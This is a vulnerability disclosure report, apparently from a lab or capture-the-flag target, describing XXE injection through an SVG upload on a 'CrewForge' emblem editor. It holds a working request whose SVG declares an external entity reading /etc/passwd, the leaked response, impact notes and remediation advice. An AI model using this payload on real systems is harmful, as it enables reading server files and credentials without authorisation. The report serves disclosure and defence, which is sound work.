## Title
CrewForge - XML External Entity (XXE) Injection and Local File Read via SVG Emblem Upload

## Description
**Affected URL:** https://designer.pwnedbox.site/index.php

An XML External Entity (XXE) injection vulnerability exists in the **Crew Emblem Editor** SVG upload functionality (`POST /index.php`) on `designer.pwnedbox.site`. When a user uploads an SVG file (`Content-Type: image/svg+xml`), the backend parses the XML document with external entity resolution enabled (`External refs supported`) and echoes extracted text content back in the JSON response (`text_content`). Because DTD declarations and external entities are not disabled, an attacker can define a `SYSTEM` entity referencing local server files (`file:///etc/passwd`) inside the uploaded SVG to read sensitive files directly from the host filesystem.

## Steps to Reproduce
1. Log in to `https://designer.pwnedbox.site/index.php` (`ViperX`) and open the **Emblem Editor** tab.
2. Select and upload a valid `.svg` file (e.g., `long-fish-11-svgrepo-com.svg`), intercepting the `POST /index.php` (`Content-Type: image/svg+xml`) request in Burp Suite.
3. Send the captured request to Burp Repeater, add a `DOCTYPE` declaration defining an external `SYSTEM` entity pointing to `file:///etc/passwd`, and reference `&payload;` inside a `<text>` element within the `<svg>` body.
4. Send the modified request and inspect the `HTTP/2 200 OK` `application/json` response to view the full contents of `/etc/passwd` disclosed inside the `text_content` field.

## POC (Proof of Concept)
**Target Endpoint:** `https://designer.pwnedbox.site/index.php`

**HTTP Request:**
```http
POST /index.php HTTP/2
Host: designer.pwnedbox.site
Cookie: PHPSESSID=7b44054f684840ff50b5f9800429d73d
Content-Type: image/svg+xml
Content-Length: 3292

<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="[http://www.w3.org/2000/svg](http://www.w3.org/2000/svg)" viewBox="0 0 1024 1024">
  <text>&payload;</text>
  <path d="M512.465455 602.763636..." fill="#51BDC4" />
</svg>
```

**HTTP Response Snippet:**
```json
{
  "status": "ok",
  "text_content": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\n...",
  "rendered": true
}
```

**Visual Evidence:**
- CrewForge **Crew Emblem Editor** (`designer.pwnedbox.site/index.php`) uploading `long-fish-11-svgrepo-com.svg`.
  <img width="1908" height="682" alt="image" src="https://github.com/user-attachments/assets/5d9d72b4-fd7b-494c-b461-f5bac6b6b3f4" /><br><br>

- Burp Suite Repeater sending `POST /index.php` (`image/svg+xml`) with an external entity (`file:///etc/passwd`) and receiving the full contents of `/etc/passwd` inside `text_content`.
  <img width="1023" height="441" alt="image" src="https://github.com/user-attachments/assets/d3272776-a009-47d3-891f-81ff758c0916" /><br>


## Impact
Because the SVG/XML processor resolves arbitrary external entities and returns parsed text contents in the API response:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Server-Side Request Forgery (SSRF):** Attackers can force the server to issue outbound HTTP/HTTPS requests to internal network services and cloud metadata endpoints.

## Remediation
1. **Disable External Entities and DTDs in SVG/XML Parsing:** Configure the server-side XML/SVG parser and image conversion library (e.g., ImageMagick / librsvg / PHP `DOMDocument`) to reject `DOCTYPE` declarations and disable external entity resolution (`LIBXML_NONET`).
2. **Sanitize Uploaded SVG Files:** Strip `<!DOCTYPE>`, `<!ENTITY>`, and external URI references from uploaded SVG files before parsing or rasterizing them to PNG, or convert SVGs inside an isolated, network-restricted sandbox.
